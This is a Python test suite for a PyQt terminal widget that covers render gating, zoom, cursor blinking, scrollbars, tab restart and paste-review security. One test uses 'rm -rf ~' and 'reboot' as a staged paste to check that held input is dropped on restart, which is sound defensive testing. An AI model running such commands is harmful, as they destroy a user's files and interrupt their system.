ok('HALF' not in _hs2.toPlainText(), 'a reader does not see a held half-drawn frame')
feed_output(_hs2, b'-DONE\x1b[?2026l')
pump(60)
eq(len(_hs2._test_renders), 0, 'a synchronized frame on a hidden tab renders nothing')
_hs2_text = _hs2.toPlainText()
ok('BEFORE' in _hs2_text and 'HALF-DONE' in _hs2_text, 'the completed frame is then readable')
_hs2.shutdown()


# HIDDEN-3. pyte keeps fewer scrolled-off rows than the document may, so a hidden tab must
# render before it evicts rows the document does not have. CANARY: without the backlog
# render the oldest lines are gone. Synchronized frames stop the render timer, so they
# take their own path.
def _hidden_backlog_text(begin, end):
    _t = _hidden_grid()
    _t.apply_scrollback(10000)
    _total = _t._screen.history.size * 2
    for _start in range(0, _total, 200):
        feed_output(_t, begin + b''.join(b'row %05d\r\n' % _n
                                         for _n in range(_start, _start + 200)) + end)
        pump(30)
    _lines = [_l.rstrip() for _l in _t.toPlainText().split('\n') if _l.startswith('row ')]
    _n_renders = len(_t._test_renders)
    _t.shutdown()
    return _lines, ['row %05d' % _n for _n in range(_total)], _n_renders, _total // 200


for _hb_name, _hb_begin, _hb_end in (('plain', b'', b''),
                                     ('synchronized', b'\x1b[?2026h', b'\x1b[?2026l')):
    _hb_have, _hb_want, _hb_renders, _hb_feeds = _hidden_backlog_text(_hb_begin, _hb_end)
    eq(_hb_have, _hb_want, 'a hidden tab keeps every %s output row' % _hb_name)
    ok(_hb_renders < _hb_feeds, 'and renders only per backlog, not per read (%d of %d, %s)'
       % (_hb_renders, _hb_feeds, _hb_name))


# --- render-loop performance + review fixes (perf cycle) ----------------------
from secure_terminal.sanitize import has_bell as _p37_has_bell

# per-tab render gating: interval branches + deferred catch-up (grid mode)
_p37g = SecureTerminal(command='/bin/cat', tui=True)
_p37g.resize(400, 300); _p37g.show(); APP.processEvents()
ok(_p37g._render_active is True and _p37g._render_interval() == 16, 'gating: active interval 16ms')
_p37g.set_render_active(False)
ok(_p37g._render_active is False and _p37g._render_interval() == _p37g._HIDDEN_RENDER_MS,
   'gating: hidden interval is the slow cadence')
_p37g._feed_bytes(b'\x1b[HCATCHUP')
ok(_p37g._screen.buffer[0][0].data == 'C', 'gating: a hidden tab still feeds its pyte model')
ok('CATCHUP' not in _p37g.document().toPlainText(), 'gating: the hidden grid render is deferred')
_p37g.set_render_active(True); APP.processEvents()
ok('CATCHUP' in _p37g.toPlainText(), 'gating: becoming active renders the frame fed while hidden')
_p37g.set_render_active(True)
ok(_p37g._render_active is True, 'gating: set_render_active is idempotent')
_p37g.shutdown()

# CLI catch-up via _flush_paint (assert on _paint_dirty, not toPlainText which flushes)
_p37c = SecureTerminal(command='/bin/cat', tui=False)
_p37c.resize(400, 300); _p37c.show(); APP.processEvents()
_p37c.set_render_active(False)
_p37c._feed_line('hello-cli\n', defer=True)
ok(_p37c._paint_dirty is True, 'gating: a hidden CLI tab defers the paint')
_p37c.set_render_active(True); APP.processEvents()
ok(_p37c._paint_dirty is False, 'gating: becoming active flushes the deferred CLI paint')
ok('hello-cli' in _p37c.toPlainText(), 'gating: the deferred CLI line shows on catch-up')
_p37c.shutdown()

# A: getter-staleness -- transcript/toPlainText force a pending grid render
_p37a = SecureTerminal(command='/bin/cat', tui=True)
_p37a.resize(400, 300); _p37a.show(); APP.processEvents()
_p37a.set_render_active(False)
_p37a._feed_bytes(b'\x1b[HFRESHFRAME'); _p37a._render_timer.start(500)
ok('FRESHFRAME' in _p37a.transcript_text(), 'A: transcript_text forces the pending grid render')
ok(not _p37a._render_timer.isActive(), 'A: the pending render was consumed')
_p37a._feed_bytes(b'\x1b[2;1HSECOND'); _p37a._render_timer.start(500)
ok('SECOND' in _p37a.toPlainText(), 'A: toPlainText forces the pending grid render too')
_p37a.shutdown()

# B: teardown guard -- set_render_active(True) on a torn-down widget must not render
_p37b = SecureTerminal(command='/bin/cat', tui=True)
_p37b.resize(400, 300); _p37b.show(); APP.processEvents()
_p37b.set_render_active(False)
_p37b.shutdown()
_p37b_rendered = []
_p37b._render_tui = lambda: _p37b_rendered.append(1)
_p37b.set_render_active(True)
ok(_p37b_rendered == [], 'B: set_render_active(True) after shutdown skips the catch-up render')
ok(_p37b._render_active is True, 'B: the flag still flips (only the render is guarded)')

# C: hidden-CLI _paint_pending is capped to scrollback (no unbounded growth)
_p37p = SecureTerminal(command='/bin/cat', tui=False)
_p37p.resize(400, 300); _p37p.show(); APP.processEvents()
_p37p._scrollback = 100
_p37p.set_render_active(False)
for _p37i in range(500):
    _p37p._feed_line('line %d\n' % _p37i, defer=True)
ok(len(_p37p._paint_pending) <= 100, 'C: hidden CLI _paint_pending capped to scrollback')
ok(len(_p37p._paint_pending_wraps) == len(_p37p._paint_pending), 'C: wraps stay parallel to pending')
_p37p.shutdown()

# D: single zoom notch applies the font once (trailing same-size apply no-ops)
_p37z = SecureTerminal(command='/bin/cat', tui=True)
_p37z.resize(400, 300); _p37z.show(); APP.processEvents()
_p37z._zoom_debounce_ms = 40
_p37z.apply_zoom(150); APP.processEvents()
_p37z_big = _p37z.font().pointSize()
ok(_p37z.current_zoom() == 150 and _p37z_big > 0, 'D: a zoom notch applies immediately (leading edge)')
_p37z._render_timer.stop()
_p37z._apply_font()
ok(not _p37z._render_timer.isActive(), 'D: a same-size _apply_font no-ops (no second relayout)')
_p37z_applied = _p37z._applied_font_size
_p37z.set_font_size(20)
ok(_p37z._applied_font_size != _p37z_applied, 'D: a genuine font-size change is not skipped')
# burst coalescing: a follow-up while the timer is armed is not applied yet
_p37z._zoom_debounce_ms = 40
_p37z.apply_zoom(120); APP.processEvents()
_p37z_f = _p37z.font().pointSize()
_p37z.apply_zoom(90)
ok(_p37z.current_zoom() == 90 and _p37z.font().pointSize() == _p37z_f,
   'D: a burst follow-up is coalesced (font not re-applied yet)')
ok(_p37z._zoom_timer.isActive(), 'D: the zoom debounce timer is armed for the final size')
_p37z.shutdown()

# has_bell fast-reject: identical to the regex path
ok(_p37_has_bell('\x07') is True, 'bell: a standalone BEL is detected')
ok(_p37_has_bell('hello world') is False, 'bell: no BEL byte -> False (fast path)')
ok(_p37_has_bell('\x1b]0;title\x07') is False, 'bell: an OSC-terminating BEL is not a standalone bell')
ok(_p37_has_bell('ring\x07now') is True, 'bell: a real BEL among text is detected')
ok(_p37_has_bell('') is False, 'bell: empty string -> False')



# --- security cycle: SEC-9 (reviewed paste dispatch) + SEC-4 (interrupted CSI leak) ---
_p9 = SecureTerminal(command='/bin/cat', tui=False)
_p9.resize(400, 300); _p9.show(); APP.processEvents()
_p9.has_foreground_program = lambda: False
_p9._bracketed_paste_active = lambda: False
_p9_disp = []
_p9._dispatch_paste = lambda r, a: _p9_disp.append((r, a))
_p9._review_active = True
_p9._pending_paste = 'a\nb'
_p9.dispatch_pending_paste('stripped')
ok(_p9_disp == [('a\nb', 'stripped')],
   'SEC-9: a resolved paste review dispatches through the sanitizing paste path')
# reject / no-op paths
_p9._review_active = True
_p9._pending_paste = 'x'
_p9.dispatch_pending_paste('reject')
ok(_p9_disp == [('a\nb', 'stripped')], 'SEC-9: a rejected paste dispatches nothing')
_p9.shutdown()

# SEC-4: an interrupted CSI (params, no final byte) must not leak its param bytes as text
_p4 = SecureTerminal(command='/bin/cat', tui=False)
_p4.resize(400, 300); _p4.show(); APP.processEvents()
_p4._feed_line('\x1b[38;5;123\nAFTER')
_p4t = _p4.toPlainText()
ok('38;5;123' not in _p4t, 'SEC-4: an interrupted CSI does not leak its param bytes as literal text')
ok('AFTER' in _p4t, 'SEC-4: the text after an interrupted CSI still renders')
_p4.shutdown()


# --- setter int32 sink clamps: a huge value cannot wrap/overflow downstream --------
# apply_paste_delay reaches the paste-review gate on a pyqtSignal(str, int) C int, where an
# out-of-int32 value WRAPS to a negative that review.py floors to 0 -- silently skipping the
# countdown and enabling the paste buttons at once. Clamp at the sink so every entry point
# (/paste-delay command, config, ctl) is safe. CANARY: pre-fix stored the raw value unclamped.
_cl = SecureTerminal(command='/bin/cat', tui=False)
_cl.resize(400, 300); _cl.show(); APP.processEvents()
_cl.apply_paste_delay(10**20)
eq(_cl._paste_delay, 2147483647,
   'apply_paste_delay clamps a huge value to int32 (no pyqtSignal wrap -> paste-review '
   'countdown still gates)')
_cl.apply_paste_delay(5)
eq(_cl._paste_delay, 5, 'apply_paste_delay keeps an in-range value')
_cl.apply_escape_limit(10**20)
eq(_cl._escape_limit, 2147483647, 'apply_escape_limit clamps a huge value to int32 at the sink')
_cl.shutdown()

# --- disabling osc_colors repaints already-rendered CLI scrollback -----------------
# apply_osc('osc_colors', False) routes through apply_theme(self._theme), which no-ops its
# own _rerender on an UNCHANGED theme (the #78 restore guard) -- so a CLI/line view kept the
# program's OSC palette colours in its scrollback. The disable branch now _rerender()s too,
# like apply_colors / apply_markings.
_oc = SecureTerminal(command='/bin/cat', tui=False)
_oc.resize(400, 300); _oc.show(); APP.processEvents()
_oc.apply_osc('osc_colors', True)
_oc._handle_osc(b'\x1b]10;#33cc99\x07')                 # record an OSC 10 default-fg override
ok(_oc._osc_palette.get('fg') == '#33cc99', 'osc_colors on: the OSC 10 fg override is recorded')
_rr = []
_orig_rr = _oc._rerender


def _oc_rerender():
    _rr.append(1)
    return _orig_rr()


_oc._rerender = _oc_rerender
_oc.apply_osc('osc_colors', False)                      # disable in CLI/line mode
_oc._rerender = _orig_rr
ok(_rr == [1],
   'disabling osc_colors re-renders the CLI/line view (repaints scrollback out of the program '
   'palette) -- apply_theme alone no-ops its _rerender on an unchanged theme')
ok(_oc._osc_palette == {}, 'disabling osc_colors clears the OSC palette back to the theme')
_oc.shutdown()


# --- zoom updates the CLI pty width (winsize) --------------------------------
# A zoom changes how many columns fit even though the widget did not resize. In
# CLI (line) mode _sync_tui_size no-ops (no pyte screen), so _apply_font must push
# the new winsize itself -- else the shell keeps formatting to the OLD wider column
# count and its prompt/line overflows the narrower viewport (right-truncated, no
# wrap, horizontal caret-follow jump). Direction, not an exact width, so it is
# font-robust: a larger glyph always yields fewer columns.
_zcw = SecureTerminal(command='/bin/cat', tui=False)
_zcw.resize(800, 400)
_zcw.show()
pump(60)
_zc_100 = _zcw._cols
_zcw.apply_zoom(200)
pump(120)                                  # past the zoom debounce
_zc_200 = _zcw._cols
_zcw.apply_zoom(100)
pump(120)
_zc_back = _zcw._cols
ok(_zc_200 < _zc_100 and _zc_back == _zc_100,
   'CLI zoom pushes the new pty width: fewer cols at 200 percent, restored at 100')
_zcw.shutdown()

# _sync_tui_size is a no-op with no pyte screen (CLI mode): its callers all guard for
# a screen (zoom takes the _set_winsize path in CLI), so exercise the guard directly.
_sts = SecureTerminal(command='/bin/cat', tui=False)
_sts._sync_tui_size()
ok(_sts._screen is None, '_sync_tui_size is a safe no-op with no pyte screen (CLI)')
_sts.shutdown()


# --- restart_as_shell: a -- PROGRAM tab drops to a shell instead of closing ---
# A tab launched to run a specific program restarts in place as a fresh login shell
# when that program exits (gnome-terminal/konsole 'restart' disposition), keeping
# the widget + its settings; a plain login-shell tab is a no-op (the window closes
# it). Drives a real short-lived child to exit, then asserts the restart.
_rs = SecureTerminal(command=['/bin/sh', '-c', 'exit 0'], tui=False)
_rs.resize(600, 300)
_rs.show()
pump(400)                                  # let the child exit (shell_exited fires)
_rs_oldpid = _rs._pid
_rs_ret = _rs.restart_as_shell()
pump(300)
_rs._write(b'echo RESTARTOK\n')
pump(500)
_rs_doc = _rs.document().toPlainText()
ok(_rs_ret is True and _rs._command is None and _rs._pid is not None
   and _rs._pid != _rs_oldpid and _rs._fd is not None
   and 'RESTARTOK' in _rs_doc,
   'restart_as_shell: a -- PROGRAM tab respawns a working login shell in place')
_rs.shutdown()

_rs2 = SecureTerminal(command=None, tui=False)
_rs2.resize(600, 300)
_rs2.show()
pump(200)
ok(_rs2.restart_as_shell() is False,
   'restart_as_shell: a plain login-shell tab is a no-op (the window closes it)')
_rs2.shutdown()

# TUI restart: the exited program's alt-screen frame is discarded and the grid replays
# a fresh banner + shell (a blank grid here would be the bug -- the old frame frozen).
_rst = SecureTerminal(command=['/bin/sh', '-c', 'exit 0'], tui=True)
_rst.resize(600, 300)
_rst.show()
pump(400)
ok(_rst.restart_as_shell() is True, 'restart_as_shell (TUI): a -- PROGRAM tab respawns')
# Sample the banner BEFORE pumping: restart_as_shell replays it into the grid
# synchronously, but a subsequent shell prompt that emits a CSI screen-clear could
# wipe the correctly-replayed banner during the pump -- a latent false-positive if we
# read it after. Assert the replay at restart time, the live shell separately.
_rst_banner = _rst.document().toPlainText()
pump(300)
_rst._write(b'echo TUIRESTART\n')
pump(500)
ok('program exited -- new shell' in _rst_banner and _rst_banner.strip() != ''
   and 'TUIRESTART' in _rst.document().toPlainText(),
   'restart_as_shell (TUI): grid replays the banner + a working shell, not a blank frame')
_rst.shutdown()

# restart rescues a launched TUI's FINAL screen into copyable scrollback when there is no
# prior primary scrollback (a tab launched STRAIGHT INTO a full-screen program). Otherwise
# rmcup restarts to a bare prompt with the last screen lost. Read the doc AT restart time,
# before pumping (a new shell's prompt could scroll the grid). Canary: old code dropped it.
_rescue = SecureTerminal(command=['/bin/cat'], tui=True)
_rescue.resize(600, 300)
_rescue.show()
pump(400)
feed_output(_rescue,
            b'\x1b[?1049h\x1b[H\x1b[2JCLAUDE_FINAL_SCREEN line one\r\nsecond line here\r\n')
pump(200)
ok(_rescue._alt_screen, 'the launched program is on the alt screen')
ok(_rescue.restart_as_shell() is True, 'restart_as_shell: the -- PROGRAM tab respawns')
_rescue_doc = _rescue.document().toPlainText()
_rescue_raw = _rescue._raw
ok('CLAUDE_FINAL_SCREEN line one' in _rescue_doc and 'second line here' in _rescue_doc,
   'restart rescues the exited TUI final screen into copyable scrollback: %r' % _rescue_doc[:200])
ok('CLAUDE_FINAL_SCREEN' in _rescue_raw,
   'the rescued frame is in _raw too (survives a later CLI<->TUI re-render)')
ok('program exited -- new shell' in _rescue_doc, 'the handover banner still follows the frame')
_rescue.shutdown()

# ...but a tab WITH real primary scrollback keeps rmcup semantics: the alt frame is NOT
# dumped into the visible scrollback (it stays in Save Transcript only), so no duplicate/noise.
_rescue2 = SecureTerminal(command=['/bin/cat'], tui=True)
_rescue2.resize(600, 300)
_rescue2.show()
pump(400)
feed_output(_rescue2, b'PRIMARY_LOG_LINE before the program\r\n')     # real primary scrollback
feed_output(_rescue2, b'\x1b[?1049h\x1b[H\x1b[2JALTONLY_FRAME here\r\n')
pump(200)
ok(_rescue2.restart_as_shell() is True, 'restart_as_shell: respawns (primary-scrollback case)')
_rescue2_doc = _rescue2.document().toPlainText()
ok('PRIMARY_LOG_LINE' in _rescue2_doc, 'the real primary scrollback is preserved')
ok('ALTONLY_FRAME' not in _rescue2_doc,
   'with real primary scrollback the alt frame is NOT dumped (rmcup preserved, no noise)')
_rescue2.shutdown()

# SECURITY: a pending paste-review (or copy) is dropped on restart -- the reviewed text
# targeted the exited program's shell; carrying it into the fresh shell would inject
# unreviewed input. The review bar is dismissed (paste_review_resolved) too.
_rsr = SecureTerminal(command=['/bin/sh', '-c', 'exit 0'], tui=False)
_rsr.resize(600, 300)
_rsr.show()
pump(400)
_rsr._review_active = True
_rsr._pending_paste = 'reviewed\ncommand'
_rsr_resolved = []
_rsr.paste_review_resolved.connect(lambda: _rsr_resolved.append(1))
ok(_rsr.restart_as_shell() is True, 'restart_as_shell clears review: restart succeeds')
ok(_rsr._review_active is False and _rsr._pending_paste is None and bool(_rsr_resolved),
   'restart_as_shell drops a pending paste-review and dismisses the bar (no injection)')
_rsr.shutdown()

# SECURITY: a STAGED multi-line paste queued for the exited program's shell is dropped
# on restart too -- else a later unrelated Enter would feed a line reviewed for the OLD
# program's context into the fresh login shell.
_rst_stage = SecureTerminal(command=['/bin/sh', '-c', 'exit 0'], tui=False)
_rst_stage.resize(600, 300)
_rst_stage.show()
pump(400)
_rst_stage._staged_paste = ['rm -rf ~', 'reboot']
ok(_rst_stage.restart_as_shell() is True,
   'restart_as_shell (held paste): restart succeeds')
ok(_rst_stage._staged_paste == [],
   'restart_as_shell drops a held paste (no leak into the new shell)')
_rst_stage.shutdown()

# --- relaunch_command: a reverted-to-shell tab re-runs its ORIGINAL program in place ---
# The inverse of restart_as_shell: after a -- PROGRAM tab has dropped to a login shell, re-run the
# remembered command IN the same widget (what a --if-absent reopen does to reuse the tab). TUI here
# so the _sync_display grid-entry branch runs (a CLI relaunch is exercised by the security case below).
_rl_cmd = ['/bin/sh', '-c', 'echo RELAUNCH_RAN; exit 0']
_rl = SecureTerminal(command=_rl_cmd, tui=True)
_rl.resize(600, 300)
_rl.show()
pump(400)                                  # the child runs (prints the sentinel) + exits
ok(_rl.restart_as_shell() is True, 'relaunch precondition: the tab reverts to a shell')
ok(_rl._command is None and _rl._exited_command == _rl_cmd,
   'restart_as_shell remembers the exited command in _exited_command')
_rl_shellpid = _rl._pid
_rl_ret = _rl.relaunch_command()
ok(_rl_ret is True
   and _rl._command == _rl_cmd and _rl._exited_command is None
   and _rl._pid is not None and _rl._pid != _rl_shellpid and _rl._fd is not None,
   'relaunch_command re-runs the original program in place (new child, command restored)')
pump(500)                                  # the relaunched program runs -> emits the sentinel again
ok('RELAUNCH_RAN' in _rl.document().toPlainText(),
   'relaunch_command actually executed the program (its output appears after the relaunch)')
_rl.shutdown()

# a plain login-shell tab (no remembered command) is a no-op
_rl2 = SecureTerminal(command=None, tui=False)
_rl2.resize(600, 300)
_rl2.show()
pump(200)
ok(_rl2.relaunch_command() is False,
   'relaunch_command: a plain login shell (no remembered command) is a no-op')
_rl2.shutdown()

# a tab still RUNNING its program is a no-op (only a reverted-shell tab relaunches)
_rl3 = SecureTerminal(command=['/bin/cat'], tui=False)
_rl3.resize(600, 300)
_rl3.show()
pump(300)
ok(_rl3.relaunch_command() is False,
   'relaunch_command: a tab still running its program is a no-op')
_rl3.shutdown()

# a FOREGROUND PROGRAM running in the fallback shell blocks relaunch: re-running would SIGHUP + kill
# it (the user's work), so relaunch refuses and the caller leaves the tab as is.
_rlf = SecureTerminal(command=['/bin/sh', '-c', 'exit 0'], tui=False)
_rlf.resize(600, 300)
_rlf.show()
pump(400)
ok(_rlf.restart_as_shell() is True, 'relaunch-guard precondition: reverted to a shell')
_rlf.has_foreground_program = lambda: True
ok(_rlf.relaunch_command() is False
   and _rlf._command is None and _rlf._exited_command == ['/bin/sh', '-c', 'exit 0'],
   'relaunch_command refuses when a foreground program runs in the fallback shell (no kill)')
_rlf.shutdown()

# SECURITY: relaunch drops a pending paste-review staged in the interim login shell, exactly as
# restart_as_shell does -- else reviewed input for the shell would inject into the relaunched program.
_rls = SecureTerminal(command=['/bin/sh', '-c', 'exit 0'], tui=False)
_rls.resize(600, 300)
_rls.show()
pump(400)
ok(_rls.restart_as_shell() is True, 'relaunch security precondition: reverted to a shell')
_rls._review_active = True
_rls._pending_paste = 'reviewed\ncommand'
_rls_resolved = []
_rls.paste_review_resolved.connect(lambda: _rls_resolved.append(1))
ok(_rls.relaunch_command() is True, 'relaunch_command clears review: relaunch succeeds')
ok(_rls._review_active is False and _rls._pending_paste is None and bool(_rls_resolved),
   'relaunch_command drops a pending paste-review (no injection into the relaunched program)')
_rls.shutdown()


# --- our own blinking cursor keeps blinking through a selection --------------
# The native Qt caret stops blinking whenever the text cursor holds a selection, so
# selecting text froze the prompt caret (konsole keeps it blinking). We hide the
# native caret and draw our own at the OUTPUT cursor, decoupled from the selection.
QApplication.setCursorFlashTime(1000)
_cur = SecureTerminal(command=['/bin/sh'], tui=False)
_cur.resize(600, 300)
_cur.show()
_cur.setFocus()
pump(200)
_cur._write(b'echo hello\n')
pump(400)
ok(_cur.cursorWidth() == 0, 'the native Qt caret is hidden (we draw our own)')
ok(_cur._blink_timer.isActive(), 'the cursor blinks (timer runs) while focused')
_cur_out = _cur._out_cursor.position()
# select some earlier text: the text cursor moves to the selection end, but the
# DRAWN cursor must stay at the output cursor and keep blinking.
_selc = _cur.textCursor()
_selc.setPosition(0)
_selc.setPosition(3, QTextCursor.MoveMode.KeepAnchor)
_cur.setTextCursor(_selc)
ok(_cur.textCursor().hasSelection()
   and _cur._cursor_anchor().position() == _cur_out
   and _cur._cursor_anchor().position() != _cur.textCursor().position(),
   'the drawn cursor stays at the output position during a selection, not the selection end')
ok(_cur._blink_timer.isActive(),
   'the cursor keeps blinking during a selection (the reported bug)')
# blink toggles and painting is safe in every branch
_cur_on0 = _cur._cursor_on
_cur._blink_cursor()
ok(_cur._cursor_on != _cur_on0, 'the blink toggles the cursor phase')
_cur.viewport().repaint()                        # draw path (focused, on)
_cur._cursor_on = False
_cur.viewport().repaint()                        # focused OFF half-cycle -> no draw
_cur.clearFocus()
pump(20)
ok(not _cur._blink_timer.isActive(),
   'blinking stops when the widget loses focus (static cursor)')
_cur.viewport().repaint()                        # unfocused draw path
_cur._shot = True
_cur.viewport().repaint()                        # shot mode -> paintEvent draws nothing
_cur._shot = False
_cur.shutdown()

# --solid-cursor / SECURE_TERMINAL_SOLID_CURSOR: an always-on, NON-blinking caret for
# deterministic screenshots. It must never run the blink timer (no OFF half-cycle) and must
# render even in shot mode (a fixed-position solid caret is byte-deterministic, unlike the
# blinking one the shot path otherwise hides).
_curs = SecureTerminal(command=['/bin/sh'], tui=False, solid_cursor=True)
_curs.resize(600, 300)
_curs.show()
_curs.setFocus()
pump(200)
_curs._write(b'echo hi\n')
pump(300)
ok(_curs._solid_cursor is True, 'solid-cursor: the flag is set from the ctor arg')
ok(not _curs._blink_timer.isActive(),
   'solid-cursor: the blink timer never runs (always-on, non-blinking) even while focused')
ok(_curs._cursor_on is True, 'solid-cursor: the caret stays in the ON phase')
_curs._shot = True
_curs.viewport().repaint()                       # shot + solid -> the caret DOES draw (no crash)
ok(_curs._cursor_on is True and not _curs._blink_timer.isActive(),
   'solid-cursor: shot mode neither starts blinking nor turns the caret off')
# Pixel proof: in shot mode the SOLID caret actually paints (the blinking one would be
# suppressed). Grab the viewport and compare the cursor bar to a blank cell a few rows below --
# they must differ, i.e. the caret left ink on the screenshot.
pump(50)
_scimg = _curs.viewport().grab().toImage()
_scr = _curs._cursor_rect()
_at_caret = _scimg.pixelColor(_scr.x(), _scr.y() + _scr.height() // 2).name()
_blank_y = min(_scimg.height() - 2, _scr.y() + _scr.height() * 4)
_at_blank = _scimg.pixelColor(_scr.x(), _blank_y).name()
ok(_at_caret != _at_blank,
   'solid-cursor: the caret is painted in a shot (cursor bar differs from a blank cell)')
_curs._shot = False
_curs.shutdown()

# The env path mirrors SECURE_TERMINAL_SHOT: --solid-cursor exports it, the ctor reads it when
# no explicit arg is passed.
os.environ['SECURE_TERMINAL_SOLID_CURSOR'] = '1'
try:
    _curse = SecureTerminal(command=['/bin/sh'], tui=False)
    _curse.resize(400, 200)
    _curse.show()
    pump(50)
    ok(_curse._solid_cursor is True,
       'solid-cursor: SECURE_TERMINAL_SOLID_CURSOR=1 sets the flag with no ctor arg')
    _curse.shutdown()
finally:
    del os.environ['SECURE_TERMINAL_SOLID_CURSOR']

# preview surface and the _out_cursor fallback draw nothing / do not crash
_cur_pv = SecureTerminal(command=['/bin/sh'], tui=False, preview=True)
_cur_pv.resize(400, 200)
_cur_pv.show()
pump(50)
ok(_cur_pv._cursor_anchor() is not None, 'a fresh widget falls back to the text cursor anchor')
_cur_pv.viewport().repaint()                     # preview -> paintEvent draws nothing
_cur_pv.shutdown()

# DECTCEM: a TUI program hiding the cursor stops us drawing it
if tui_available():
    _cur_tui = SecureTerminal(command='/bin/cat', tui=True)
    _cur_tui.resize(500, 300)
    _cur_tui.show()
    _cur_tui.setFocus()
    feed_output(_cur_tui, b'hi')
    pump(120)
    ok(_cur_tui._cursor_visible, 'the TUI cursor is visible by default')
    feed_output(_cur_tui, b'\x1b[?25l')          # DECTCEM hide
    pump(120)
    ok(not _cur_tui._cursor_visible, 'a TUI program hiding the cursor (DECTCEM) stops drawing it')
    _cur_tui.viewport().repaint()                # not-visible -> paintEvent draws nothing
    feed_output(_cur_tui, b'\x1b[?25h')          # DECTCEM show
    pump(120)
    ok(_cur_tui._cursor_visible, 'the cursor returns when the program shows it again')
    _cur_tui.shutdown()


# --- blink survives continuous TUI output; resets solid only on a cursor MOVE -----
# A continuously-rendering TUI (Claude Code's spinner) re-renders faster than the blink
# half-cycle. The OLD code forced _cursor_on=True on EVERY grid render, so the OFF phase
# never showed and the cursor looked permanently solid. Now a render resets the blink SOLID
# only when the output cursor actually MOVES. Alt screen: a fixed full-height grid, so a
# stationary cell keeps a stable document position (no reflow shifting it).
if tui_available():
    QApplication.setCursorFlashTime(1000)
    _blink = SecureTerminal(command='/bin/cat', tui=True)
    _blink.resize(500, 300)
    _blink.show()
    _blink.setFocus()
    feed_output(_blink, b'\x1b[?1049h')          # alt screen: fixed full-height grid
    feed_output(_blink, b'\x1b[3;5H')            # position the caret (no draw -> stays put)
    pump(120)
    _blink_p = _blink._blink_pos
    ok(_blink_p is not None, 'the output-cursor position is tracked for the blink')
    _blink._cursor_on = False                    # simulate the blink OFF half-cycle
    # Render directly, without the event loop: a late focus, resize or blink-timer event
    # would also reset the phase and is not under test here.
    # a redraw that leaves the caret where it was (draw elsewhere, return the caret to the
    # SAME cell) must NOT force the cursor solid -- else a spinner pins it and it never blinks.
    feed_output(_blink, b'\x1b[9;1Hspin\x1b[3;5H')
    _blink._render_tui()
    ok(_blink._cursor_on is False,
       'a redraw that does not move the caret keeps the blink phase (does not pin solid)')
    ok(_blink._blink_pos == _blink_p, 'a no-move redraw leaves the tracked blink position')
    _blink._cursor_on = False
    feed_output(_blink, b'\x1b[6;2Hx')           # move the caret to a new cell
    pump(120)
    ok(_blink._cursor_on is True, 'moving the output cursor resets it solid (visible while typing)')
    ok(_blink._blink_pos != _blink_p, 'a cursor move updates the tracked blink position')
    _blink.shutdown()


# --- alt-screen shows NO vertical scrollbar (static slack + zoom growth) ---------
# Alt-screen has no scrollback (the wheel is sent to the child as arrow keys), so it must
# never expose a vertical scroll range. A no-scrollback grid can still raise a spurious range
# (an exact-fit fencepost, or a banner inset), so the policy is forced AlwaysOff whenever the
# grid is a fixed canvas (alt screen, or a primary grid with no promoted scrollback) and
# AsNeeded only once the primary grid holds real scrollback. Zoom must not grow the range.
if tui_available():
    _vs = SecureTerminal(command='/bin/cat', tui=True)
    _vs.resize(500, 300)
    _vs.show()
    pump(50)
    feed_output(_vs, b'\x1b[?1049h')             # enter alt screen
    pump(120)
    ok(_vs.verticalScrollBarPolicy() == Qt.ScrollBarPolicy.ScrollBarAlwaysOff,
       'alt-screen forces the vertical scrollbar OFF (no scrollback, no spurious slack)')
    for _z in (110, 130, 150, 180):              # zoom band: the range must not grow
        _vs.apply_zoom(_z)
        pump(60)
    ok(_vs.verticalScrollBarPolicy() == Qt.ScrollBarPolicy.ScrollBarAlwaysOff,
       'zooming an alt-screen TUI keeps the vertical scrollbar OFF (no growing scroll-up)')
    _vs.apply_zoom(100)
    pump(60)
    feed_output(_vs, b'\x1b[?1049l')             # leave alt screen
    pump(120)
    # An EMPTY primary buffer is itself a fixed canvas (no scrollback), so it stays OFF --
    # the forced-OFF is lifted only once real scrollback exists. Feed more than a screen of
    # output, then the primary grid must return to AsNeeded (history reachable again).
    for _vz in range(_vs._screen.lines * 3):
        feed_output(_vs, ('primary scrollback %03d\r\n' % _vz).encode())
    pump(120)
    ok(_vs.verticalScrollBarPolicy() == Qt.ScrollBarPolicy.ScrollBarAsNeeded,
       'leaving alt-screen returns AsNeeded once the primary grid has real scrollback')
    _vs.shutdown()


# --- winsize: the scrollbar width is reserved across the whole primary buffer, but
# NOT in the alt screen (a fixed canvas that can never gain a bar) --------------
# Reserving it everywhere in the primary buffer keeps the column count STABLE across an
# AsNeeded bar toggle AND across the no-scrollback -> scrollback transition (no SIGWINCH
# flicker/reflow -- nano). The alt screen can never show a bar (leaving it returns to the
# primary buffer), so reserving its width just wastes a column and the child wraps one
# early (premature word wrap): there the reserve is dropped and the column reclaimed.
# Pre-fix the reserve was unconditional, so the alt screen matched the primary width
# instead of being one scrollbar wider (this asserts the reclaim + the stability).
_fw = SecureTerminal(command='/bin/cat', tui=True)
_fw.resize(600, 300)
_fw.show()
pump(40)
_bar_w = _fw.verticalScrollBar().sizeHint().width()
# Primary buffer, bar forced visible: Qt removes the bar from the viewport.
_fw.setVerticalScrollBarPolicy(Qt.ScrollBarPolicy.ScrollBarAlwaysOn)
pump(30)
_w_on = _fw._text_area()[0]
# Primary buffer, AsNeeded with the bar hidden: the reserve subtracts the bar width, so
# the text width MATCHES the shown-bar width -- stable across the toggle (flicker guard).
_fw.setVerticalScrollBarPolicy(Qt.ScrollBarPolicy.ScrollBarAsNeeded)
pump(30)
_w_primary = _fw._text_area()[0]
ok(_w_on == _w_primary,
   'primary buffer reserves the scrollbar width whether the bar shows (no flicker loop)')
# Alt screen: the bar can never appear, so the reserve is dropped and the text width is
# one scrollbar WIDER -- the reclaimed column that fixes premature wrap.
feed_output(_fw, b'\x1b[?1049h')                 # enter the alt screen
pump(60)
_w_alt = _fw._text_area()[0]
ok(_w_alt == _w_primary + _bar_w,
   'alt screen reclaims the reserved scrollbar column (no premature wrap)')
# Leaving the alt screen returns to the reserved-width primary column count (no jump loop).
feed_output(_fw, b'\x1b[?1049l')
pump(60)
ok(_fw._text_area()[0] == _w_primary,
   'leaving the alt screen restores the stable primary column count')
_fw.shutdown()

# A CLI tab keeps its own scrollback while a program holds the alt screen, so its bar can
# still appear: the reserve must stay, or the column count goes stale once it does.
_cw = SecureTerminal(command='/bin/cat', tui=False)
_cw.resize(600, 300)
_cw.show()
pump(40)
ok(not _cw.verticalScrollBar().isVisible(), 'CLI tab without scrollback hides the bar')
_cw_primary = _cw._text_area()[0]
feed_output(_cw, b'\x1b[?1049h')
pump(60)
